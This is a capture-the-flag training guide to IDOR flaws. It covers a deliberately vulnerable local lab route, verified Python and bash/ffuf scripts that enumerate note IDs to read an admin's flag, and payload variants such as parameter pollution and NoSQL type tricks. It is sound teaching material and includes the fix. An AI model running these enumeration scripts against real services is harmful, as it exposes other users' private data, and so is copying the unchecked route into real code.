# IDOR (Insecure Direct Object Reference)

> **Category:** Web · Auth · **Difficulty:** Beginner · **Lab demo:** `solves/s26_idor.py` (verified ✔)
> **Related:** [25 Broken access control](../../challenge-types/broken-access-control/README.md) (functions) · [38 API authorization](../../challenge-types/api-authorization-flaws/README.md) (OWASP API1 BOLA)
> **Practice first:** exercise W26 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The app uses an identifier you control (`/notes/7`, `?invoice=1003`, `{"user_id": 42}`) to fetch an object, and never checks that the object **belongs to you**. Change the ID and you get someone else's data. This is *horizontal* privilege escalation.
- **Objective:** Read or modify another user's objects (often the admin's, holding the flag).
- **Concepts:** Object-level authorization; predictable vs unpredictable IDs (which is *not* a fix on its own); enumeration.
- **Why organisers use it:** It's the most common API bug in the real world (OWASP API1:2023 Broken Object Level Authorization).
- **Difficulty:** Beginner (sequential IDs) to Intermediate (IDs leaked elsewhere, encoded or hashed IDs).

## Recognition
- **Signals:** Numeric or short IDs in URLs, JSON bodies, or headers; your own objects have IDs like 7, 1043 or `INV-2026-0042`; an "export"/"download" endpoint with `?id=`; GUIDs that appear elsewhere in responses (leaked).
- **Descriptions:** "View your invoices", "Your notes are private", "Each user can only see their own orders".
- **Distinguish from [25](../../challenge-types/broken-access-control/README.md):** same *function* (view note), different *object* (someone else's note).

## Prerequisites
- **Essential:** Authorization must be checked **per object**: `note.owner == current_user`. Authentication alone (a valid token) isn't enough.
- **Helpful:** ID formats: sequential integers; timestamps; base64 of integers (`MTA0Mw==` → `1043`); MD5 of integers (`c4ca4238…` = md5("1")); UUIDv1 (time-based, partly predictable); UUIDv4 (random, but often leaked via other endpoints).
- **Advanced:** IDOR in write operations (PUT/DELETE), parameter pollution (`?id=7&id=1`), JSON arrays (`{"id":[7,1]}`), wildcard values (`*`, `%`), IDs in nested objects, GraphQL `node(id:)`.

## Tools
| Tool | Use | Command |
|---|---|---|
| Burp Intruder / ffuf | Enumerate ID ranges | `ffuf -u http://t/api/notes/FUZZ -w <(seq 1 1000) -H 'Authorization: Bearer X' -mc 200` |
| Python requests | Enumerate + filter by owner | see solve |
| Burp Autorize | Replay requests with another user's session | — |
| `encoding_detector.py` | Decode encoded IDs | `python3 encoding_detector.py MTA0Mw==` |

### Scripts and automation
- **Generic enumerator** (adapt the URL pattern and the "mine" test):
  ```python
  import requests, concurrent.futures as cf
  H = {"Authorization": "Bearer TOKEN"}
  def get(i):
      r = requests.get(f"{BASE}/api/notes/{i}", headers=H)
      return i, r.status_code, r.text[:120]
  with cf.ThreadPoolExecutor(10) as ex:
      for i, s, t in ex.map(get, range(1, 501)):
          if s == 200: print(i, t)
  ```
- **Encoded-ID generator:** `python3 -c "import base64;[print(base64.b64encode(str(i).encode()).decode()) for i in range(1,100)]"`

## Solving workflow
1. **Create two accounts if you can** (A and B). This is the cleanest IDOR test: does A's token read B's object?
2. **List every request containing an ID:** path, query, body, headers and cookies.
3. **Decode IDs** that aren't plain numbers (base64, hex, hashes of small integers).
4. **Change the ID** to another known one (B's, or ±1) with A's session. *Expect:* 403/404 if safe; **200 with B's data** means IDOR.
5. **Enumerate** a sensible range; filter responses by `owner != you`, or by size differences.
6. **Test write operations** (PUT/PATCH/DELETE) the same way.
7. **If IDs are random:** search other responses for leaked IDs (lists, comments, search results, websockets).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our note-taking API keeps your notes private. Here's a demo account token: `alice-token`."* Target: `http://localhost:5000/idor/api/`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/auth.py:idor_note -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.get("/idor/api/notes/<int:nid>")
def idor_note(nid):
    if request.headers.get("Authorization") != "Bearer alice-token":
        return {"error": "auth required"}, 401
    if nid not in NOTES:
        return {"error": "not found"}, 404
    owner, text = NOTES[nid]                                 # ownership never checked
    return {"id": nid, "owner": owner, "text": text}
```
<!-- END lab-source routes/auth.py:idor_note -->

**Solve script:**
<!-- BEGIN demo-code s26 -->
_File: `challenges/web/scripts/lab/solves/s26_idor.py`_

```python
"""26 IDOR: object IDs in the URL, no ownership check."""
import requests
from common import BASE, step, show, find_flag, done

H = {"Authorization": "Bearer alice-token"}
step("Our own notes")
mine = requests.get(f"{BASE}/idor/api/me/notes", headers=H).json()
show("mine", mine)
show("note 7", requests.get(f"{BASE}/idor/api/notes/7", headers=H).json())
step("IDs are small integers. Enumerate 1..20 and keep anything not owned by us")
flag = None
for i in range(1, 21):
    r = requests.get(f"{BASE}/idor/api/notes/{i}", headers=H)
    if r.status_code == 200 and r.json()["owner"] != "alice":
        show(f"note {i}", r.json())
        flag = flag or find_flag(r.text)
done(flag)
```
<!-- END demo-code s26 -->

**Actual output:**
<!-- BEGIN demo-output s26 -->
```text
$ python3 solves/s26_idor.py
[*] Our own notes
    mine: {'notes': [7]}
    note 7: {'id': 7, 'owner': 'alice', 'text': "alice's note"}
[*] IDs are small integers. Enumerate 1..20 and keep anything not owned by us
    note 1: {'id': 1, 'owner': 'admin', 'text': 'FLAG{sequential_ids_enumerate}'}
    note 2: {'id': 2, 'owner': 'admin', 'text': 'buy milk'}
[+] FLAG: FLAG{sequential_ids_enumerate}
```
<!-- END demo-output s26 -->

**Interpretation:** Alice owns note 7. IDs are small integers, so we enumerated 1–20 with Alice's token and kept notes whose owner wasn't Alice. Notes 1 and 2 belong to admin and were returned; note 1 holds the flag.

**Why it works:** The handler verifies the token (authentication) and then fetches by ID without comparing `owner` to the requesting user (authorization). Fix: `WHERE id = ? AND owner = ?`, returning 404 otherwise.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s26 -->
_File: `challenges/web/scripts/lab/solves/s26_idor.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 26 IDOR from a Kali terminal: enumerate note IDs with ffuf (or a curl loop) using alice's token; keep others' notes.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; H='Authorization: Bearer alice-token'
curl -s -H "$H" $T/idor/api/me/notes | jq -c .
seq 1 20 > /tmp/wk/ids.txt
ffuf -s -u "$T/idor/api/notes/FUZZ" -w /tmp/wk/ids.txt -H "$H" -mc 200 | sort -n | tr '\n' ' '; echo "<- readable IDs"
for i in $(ffuf -s -u "$T/idor/api/notes/FUZZ" -w /tmp/wk/ids.txt -H "$H" -mc 200); do
  curl -s -H "$H" $T/idor/api/notes/$i | jq -c 'select(.owner != "alice")'
done | tee /tmp/wk/w26
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w26 | head -1)"
```
<!-- END demo-kali s26 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s26 -->
```text
$ bash solves/s26_idor.sh
{"notes":[7]}
1 2 7 <- readable IDs
{"id":1,"owner":"admin","text":"FLAG{sequential_ids_enumerate}"}
{"id":2,"owner":"admin","text":"buy milk"}
[+] FLAG: FLAG{sequential_ids_enumerate}
```
<!-- END demo-kali-output s26 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Only testing reads:** updates and deletes are often less protected.
- **Starting enumeration at your own ID:** admin objects are usually the *lowest* IDs (1, 2…).
- **Treating UUIDs as safe:** they're unguessable but often leaked elsewhere. Search all responses.
- **404 vs 403 meaning:** 403 for others' objects but 404 for missing ones lets you enumerate *existence*, which is still useful.
- **Dead end:** the server consistently 403s other users' IDs (including via write methods, encodings and parameter pollution). Authorization is in place.

### Advanced techniques and variations
- **Parameter pollution:** `?id=7&id=1`, `{"id":7,"id":1}` (the last key wins in many JSON parsers).
- **Type tricks:** `{"id": "1"}` vs `1`, `{"id": [1]}`, `{"id": {"$gt": 0}}` (NoSQL).
- **Indirect references:** `/api/users/me/notes/1` vs `/api/notes/1`: different code paths, different checks.
- **GraphQL `node(id:"VXNlcjox")`:** base64 global IDs (`User:1`).
- **Mass assignment of owner fields** when creating objects ([38](../../challenge-types/api-authorization-flaws/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | IDs in URLs/bodies; "your own X only" |
| **First 3 actions** | note your object IDs · try ID−1 / 1 / 2 with your session · enumerate a range, filter by owner |
| **Tools** | Burp Intruder/Autorize, ffuf with `seq`, requests |
| **Key payloads** | `/notes/1` · `?id=7&id=1` · `{"id":[1]}` · decoded/encoded variants |
| **Next steps** | admin object → flag; write IDOR → modify admin data |
| **Pitfalls** | reads only, starting high, trusting UUIDs |
